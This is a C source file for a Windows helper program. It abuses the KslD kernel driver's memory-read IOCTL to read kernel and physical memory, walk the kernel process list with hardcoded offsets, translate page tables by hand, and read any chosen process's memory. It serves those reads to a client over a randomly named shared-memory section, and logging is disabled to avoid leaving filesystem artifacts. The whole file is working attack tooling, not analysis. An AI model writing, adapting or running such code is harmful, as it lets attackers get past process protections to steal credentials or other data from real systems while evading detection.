/* ksld_helper.c — Shared-memory server for KslD memory reads.
 * Protocol (ring buffer in named section):
 *   cmd 0: PING → resp_ok=1
 *   cmd 1: ATTACH pid → resp_ok + resp_peb
 *   cmd 2: READ addr+size → resp_ok + data[]
 *   cmd 3: BATCH count+items → resp_ok + data[]
 *   cmd 0xFF: EXIT
 */
#include <windows.h>
#include <psapi.h>
#include <stdio.h>
#include <string.h>
#include <stdarg.h>
#include <intrin.h>
#pragma comment(lib,"advapi32.lib")
#pragma comment(lib,"psapi.lib")

#define KSLD_IOCTL  0x222044
#define SHMEM_SIZE  (2*1024*1024)
#define SHMEM_MAGIC 0x4E584B44
#define DATA_OFF    0x100

/* Shared memory layout */
#pragma pack(push, 1)
typedef struct {
    volatile ULONG  magic;        /* 0x000 */
    volatile ULONG  helper_ready; /* 0x004 */
    volatile ULONG64 helper_pid;  /* 0x008 */
    volatile LONG   req_seq;      /* 0x010 */
    volatile LONG   resp_seq;     /* 0x014 */
    volatile BYTE   req_cmd;      /* 0x018 */
    volatile BYTE   resp_ok;      /* 0x019 */
    USHORT          reserved;     /* 0x01A */
    volatile ULONG  req_pid;      /* 0x01C */
    volatile ULONG64 req_addr;    /* 0x020 */
    volatile ULONG  req_size;     /* 0x028 */
    volatile ULONG  resp_size;    /* 0x02C */
    volatile ULONG64 resp_peb;    /* 0x030 */
    BYTE            pad[0x100-0x38]; /* pad to 0x100 */
} SHM_HEADER;
#pragma pack(pop)

static HANDLE g_dev = INVALID_HANDLE_VALUE;
static ULONG64 g_ntbase = 0;
static ULONG64 g_target_cr3 = 0;
static ULONG64 g_target_peb = 0;
static ULONG   g_target_pid = 0;

static int mm_copy(ULONG64 addr, void* buf, DWORD size, int phys) {
    if (g_dev == INVALID_HANDLE_VALUE || !size) return 0;
    struct{ULONG cmd,res;ULONG64 addr,sz;ULONG dir,pad;} in = {0x0C,0,addr,size,phys?1u:2u,0};
    DWORD outsz = size < 4096 ? 4096 : size + 256;
    BYTE* out = (BYTE*)malloc(outsz); if (!out) return 0;
    memset(out,0,outsz); DWORD ret=0;
    BOOL ok = DeviceIoControl(g_dev,KSLD_IOCTL,&in,32,out,outsz,&ret,NULL);
    if (ok && ret >= size) memcpy(buf,out,size); else ok = FALSE;
    free(out); return ok ? 1 : 0;
}
static ULONG64 kread64(ULONG64 a){ULONG64 v=0;mm_copy(a,&v,8,0);return v;}
static ULONG   kread32(ULONG64 a){ULONG v=0;mm_copy(a,&v,4,0);return v;}
static ULONG64 phys_u64(ULONG64 a){ULONG64 v=0;mm_copy(a,&v,8,1);return v;}

static ULONG64 virt_to_phys(ULONG64 cr3, ULONG64 va) {
    ULONG64 e=phys_u64((cr3&~0xFFFULL)+((va>>39)&0x1FF)*8); if(!(e&1)) return 0;
    ULONG64 p3=phys_u64((e&0xFFFFFFFFF000ULL)+((va>>30)&0x1FF)*8); if(!(p3&1)) return 0;
    if(p3&0x80) return (p3&0xFFFFC0000000ULL)+(va&0x3FFFFFFFULL);
    ULONG64 p2=phys_u64((p3&0xFFFFFFFFF000ULL)+((va>>21)&0x1FF)*8); if(!(p2&1)) return 0;
    if(p2&0x80) return (p2&0xFFFFFFE00000ULL)+(va&0x1FFFFFULL);
    ULONG64 p1=phys_u64((p2&0xFFFFFFFFF000ULL)+((va>>12)&0x1FF)*8); if(!(p1&1)) return 0;
    return (p1&0xFFFFFFFFF000ULL)+(va&0xFFFULL);
}

static ULONG64 find_ntoskrnl(void) {
    LPVOID d[1024]; DWORD n;
    EnumDeviceDrivers(d, sizeof(d), &n);
    for (DWORD i = 0; i < n/sizeof(LPVOID); i++) {
        char nm[256]; GetDeviceDriverBaseNameA(d[i], nm, 256);
        if (!_stricmp(nm, "ntoskrnl.exe")) return (ULONG64)d[i];
    }
    return 0;
}

static int ksld_init(void) {
    g_dev = CreateFileW(L"\\\\.\\KslD", GENERIC_READ|GENERIC_WRITE,
        FILE_SHARE_READ|FILE_SHARE_WRITE, NULL, OPEN_EXISTING, 0, NULL);
    if (g_dev == INVALID_HANDLE_VALUE) {
        SC_HANDLE scm = OpenSCManagerW(NULL,NULL,SC_MANAGER_ALL_ACCESS);
        if (scm) { SC_HANDLE svc = OpenServiceW(scm,L"KslD",SERVICE_ALL_ACCESS);
            if (svc) { StartServiceW(svc,0,NULL); CloseServiceHandle(svc); }
            CloseServiceHandle(scm); }
        Sleep(500);
        g_dev = CreateFileW(L"\\\\.\\KslD", GENERIC_READ|GENERIC_WRITE,
            FILE_SHARE_READ|FILE_SHARE_WRITE, NULL, OPEN_EXISTING, 0, NULL);
    }
    if (g_dev == INVALID_HANDLE_VALUE) return 0;
    g_ntbase = find_ntoskrnl(); if (!g_ntbase) return 0;
    USHORT mz = 0;
    if (!mm_copy(g_ntbase, &mz, 2, 0) || mz != 0x5A4D) return 0;
    return 1;
}

/* Win11 26300 EPROCESS offsets */
#define OFF_LINKS 0x1D8
#define OFF_PID   0x1D0
#define OFF_DTB   0x028
#define OFF_NAME  0x338
#define OFF_PEB   0x2E0

static int attach_pid(ULONG pid) {
    if (pid == g_target_pid && g_target_cr3) return 1;
    g_target_cr3 = 0; g_target_pid = 0; g_target_peb = 0;

    HMODULE uNt = LoadLibraryExA("ntoskrnl.exe", NULL, DONT_RESOLVE_DLL_REFERENCES);
    if (!uNt) return 0;
    FARPROC pSys = GetProcAddress(uNt, "PsInitialSystemProcess");
    ULONG64 sysEproc = 0;
    if (pSys) sysEproc = kread64(g_ntbase + ((ULONG64)pSys - (ULONG64)uNt));
    FreeLibrary(uNt);
    if (!sysEproc) return 0;

    ULONG64 head = sysEproc + OFF_LINKS, flink = kread64(head);
    if (!flink || flink == head) return 0;
    for (int i = 0; i < 1000 && flink && flink != head; i++) {
        ULONG64 ep = flink - OFF_LINKS;
        if (kread32(ep + OFF_PID) == pid) {
            ULONG64 dtb = kread64(ep + OFF_DTB);
            if (dtb & ~0xFFFULL) {
                g_target_cr3 = dtb & ~0xFFFULL;
                g_target_peb = kread64(ep + OFF_PEB);
                g_target_pid = pid;
                return 1;
            }
        }
        flink = kread64(flink);
    }
    return 0;
}

static int read_target(ULONG64 va, void* out, DWORD n) {
    if (!g_target_cr3 || !out || !n) return 0;
    BYTE* dst = (BYTE*)out; DWORD done = 0;
    while (done < n) {
        DWORD rem = 0x1000 - (DWORD)(va & 0xFFF);
        DWORD chunk = (n - done < rem) ? n - done : rem;
        ULONG64 pa = virt_to_phys(g_target_cr3, va);
        if (!pa || !mm_copy(pa, dst + done, chunk, 1)) return 0;
        va += chunk; done += chunk;
    }
    return 1;
}

/* Batch item in data region */
#pragma pack(push, 1)
typedef struct { ULONG64 addr; ULONG size; } BATCH_ITEM;
#pragma pack(pop)

static FILE* g_log = NULL;
static void hlog(const char* fmt, ...) {
    /* DISABLED: No logging to avoid filesystem artifacts
    if (!g_log) g_log = fopen("C:\\Windows\\Temp\\ksld_helper.log","w");
    if (!g_log) return;
    va_list a; va_start(a, fmt); vfprintf(g_log, fmt, a); va_end(a);
    fprintf(g_log, "\n"); fflush(g_log);
    */
    (void)fmt; /* suppress unused warning */
}

static void gen_section_name(char* out, int len) {
    LARGE_INTEGER ctr; QueryPerformanceCounter(&ctr);
    DWORD pid = GetCurrentProcessId();
    ULONG64 seed = ctr.QuadPart ^ ((ULONG64)pid << 32);
    const char hex[] = "0123456789abcdef";
    for (int i = 0; i < len; i++) {
        seed = seed * 6364136223846793005ULL + 1442695040888963407ULL;
        out[i] = hex[(seed >> 32) & 0xF];
    }
    out[len] = 0;
}

int main(int argc, char** argv) {
    hlog("=== NxKslD Helper v3 (shmem) ===");
    if (!ksld_init()) { hlog("KslD init failed (err=%lu)", GetLastError()); return 1; }
    hlog("KslD init OK: ntoskrnl=0x%llX", (unsigned long long)g_ntbase);

    /* Generate random section name */
    char sect_name[32];
    gen_section_name(sect_name, 8);
    hlog("Section name: %s", sect_name);

    /* Create shared memory */
    HANDLE hMap = CreateFileMappingA(INVALID_HANDLE_VALUE, NULL, PAGE_READWRITE,
        0, SHMEM_SIZE, sect_name);
    if (!hMap) { hlog("CreateFileMapping failed: %lu", GetLastError()); return 1; }

    SHM_HEADER* shm = (SHM_HEADER*)MapViewOfFile(hMap, FILE_MAP_ALL_ACCESS, 0, 0, SHMEM_SIZE);
    if (!shm) { hlog("MapViewOfFile failed: %lu", GetLastError()); CloseHandle(hMap); return 1; }
    BYTE* data = (BYTE*)shm + DATA_OFF;

    memset(shm, 0, sizeof(SHM_HEADER));
    shm->magic = SHMEM_MAGIC;
    shm->helper_pid = GetCurrentProcessId();
    MemoryBarrier();
    shm->helper_ready = 1;

    /* Write section name to temp file */
    char tmppath[MAX_PATH];
    GetTempPathA(MAX_PATH, tmppath);
    strcat(tmppath, "nxk.id");
    FILE* f = fopen(tmppath, "w");
    if (f) { fprintf(f, "%s", sect_name); fclose(f); }
    hlog("Wrote section name to %s", tmppath);

    /* Spin loop processing requests */
    hlog("Entering request loop...");
    while (1) {
        LONG cur_req = shm->req_seq;
        LONG cur_resp = shm->resp_seq;
        if (cur_req == cur_resp) {
            _mm_pause();
            Sleep(0);
            continue;
        }

        BYTE cmd = shm->req_cmd;
        if (cmd == 0xFF) { hlog("Exit requested"); break; }

        if (cmd == 0) { /* PING */
            shm->resp_ok = 1;
        }
        else if (cmd == 1) { /* ATTACH */
            ULONG pid = shm->req_pid;
            BYTE ok = (BYTE)attach_pid(pid);
            shm->resp_ok = ok;
            shm->resp_peb = g_target_peb;
        }
        else if (cmd == 2) { /* READ */
            ULONG64 addr = shm->req_addr;
            ULONG sz = shm->req_size;
            ULONG max_data = SHMEM_SIZE - DATA_OFF;
            if (sz > max_data) sz = max_data;
            memset(data, 0, sz);
            shm->resp_ok = (BYTE)read_target(addr, data, sz);
            shm->resp_size = sz;
        }
        else if (cmd == 3) { /* BATCH */
            ULONG count = *(ULONG*)data;
            if (count > 64) count = 64;
            BATCH_ITEM* items = (BATCH_ITEM*)(data + 4);
            /* Calculate total response size and ensure it fits */
            DWORD resp_off = 0;
            ULONG max_data = SHMEM_SIZE - DATA_OFF;
            /* Process into a temp buffer to avoid overwriting input */
            DWORD total_resp = 0;
            for (ULONG i = 0; i < count; i++) total_resp += 1 + items[i].size;
            BYTE* resp = (BYTE*)malloc(total_resp);
            if (resp) {
                DWORD off = 0;
                for (ULONG i = 0; i < count; i++) {
                    ULONG sz = items[i].size;
                    memset(resp + off + 1, 0, sz);
                    resp[off] = (BYTE)read_target(items[i].addr, resp + off + 1, sz);
                    off += 1 + sz;
                }
                if (total_resp <= max_data) memcpy(data, resp, total_resp);
                shm->resp_size = total_resp;
                shm->resp_ok = 1;
                free(resp);
            } else {
                shm->resp_ok = 0;
                shm->resp_size = 0;
            }
        }

        MemoryBarrier();
        InterlockedExchange(&shm->resp_seq, cur_req);
    }

    UnmapViewOfFile(shm);
    CloseHandle(hMap);
    CloseHandle(g_dev);
    /* Clean up temp file */
    DeleteFileA(tmppath);
    if (g_log) fclose(g_log);
    return 0;
}
